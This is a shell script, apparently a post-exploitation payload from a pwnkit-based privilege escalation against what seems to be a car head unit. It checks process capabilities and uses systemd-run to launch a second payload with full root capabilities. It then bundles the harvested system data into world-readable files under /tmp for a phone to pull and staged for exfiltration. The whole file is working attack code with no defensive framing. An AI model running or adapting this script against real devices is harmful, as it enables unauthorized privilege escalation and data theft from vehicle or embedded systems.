#!/bin/sh
# pivot-fullcaps.sh — pwnkit /tmp/.pkroot payload. Full-caps pivot: premise check + launch
# fc_payload.sh via systemd-run (PREFERRED — a brand-new transient unit inherits the system
# manager's FULL caps [no CapBnd, no User=] → DAC_OVERRIDE+MAC_OVERRIDE; and it CANNOT cascade/
# hang the HU, safe). All LOCAL (no :2021). fc_payload is READ-ONLY (harvests SysAct etc. — no HU
# writes). We bundle its /var outputs into ONE phone-readable file for a robust pull.
set -u
O=/var/opt/swmp/mbtk/fc; mkdir -p "$O" 2>/dev/null; chmod 777 "$O" 2>/dev/null
B=/tmp/artifacts; rm -rf "$B" 2>/dev/null; mkdir -p "$B" 2>/dev/null; chmod 777 "$B" 2>/dev/null
PR="$O/premise.txt"; : > "$PR"
{
echo "=== PREMISE $(date 2>/dev/null) ==="
echo "our-id: $(id)"; echo "our-CapEff: $(grep CapEff /proc/self/status)"
echo "PID1-caps (full CapBnd => every root svc = full caps):"; grep -E 'Cap(Prm|Eff|Bnd)' /proc/1/status 2>&1
echo "systemd-run: $(ls -la /usr/bin/systemd-run /lib/systemd/systemd-run /bin/systemd-run 2>&1 | tr '\n' '|')"
echo "varrun-unit: $(systemctl list-units 2>/dev/null | grep -i varrun | tr '\n' '|')"
echo "checkVARRUNLink: $(ls -la /opt/sys/bin/checkVARRUNLink.sh 2>&1)"
} >> "$PR" 2>&1
SR=$(ls /usr/bin/systemd-run /lib/systemd/systemd-run /bin/systemd-run 2>/dev/null | head -1)
if [ -n "$SR" ]; then
  echo "LAUNCH via $SR (systemd-run --wait preferred; fallbacks)" >> "$PR"
  "$SR" --wait --pipe /bin/sh /tmp/fc_payload.sh >> "$PR" 2>&1 \
    || "$SR" --wait /bin/sh /tmp/fc_payload.sh >> "$PR" 2>&1 \
    || { "$SR" /bin/sh /tmp/fc_payload.sh >> "$PR" 2>&1; i=0; while [ $i -lt 45 ]; do [ -f "$O/fc_harvest.txt" ] && break; i=$((i+1)); sleep 2; done; }
  echo "post-run $O:" >> "$PR"; ls -la "$O" >> "$PR" 2>&1
else
  echo "NO systemd-run — STOP (the checkVARRUNLink bind-pivot fallback is not auto-run)." >> "$PR"
fi
# bundle ALL fc outputs into ONE phone-readable file (cat, not tar — avoids the tar-exec block)
: > "$B/fc_bundle.txt"
for f in "$O"/*; do [ -f "$f" ] && { echo "===FCFILE $(basename "$f")==="; cat "$f"; echo; } ; done >> "$B/fc_bundle.txt" 2>/dev/null
chmod 666 "$B/fc_bundle.txt" 2>/dev/null
echo "FC_BUNDLE_READY bytes=$(wc -c <"$B/fc_bundle.txt" 2>/dev/null)" >> "$PR"
# mirror the premise key lines to pk_proof (always exfils via the driver)
cp "$PR" /tmp/pk_proof.txt 2>/dev/null; chmod 666 /tmp/pk_proof.txt 2>/dev/null
echo "FC_DONE"
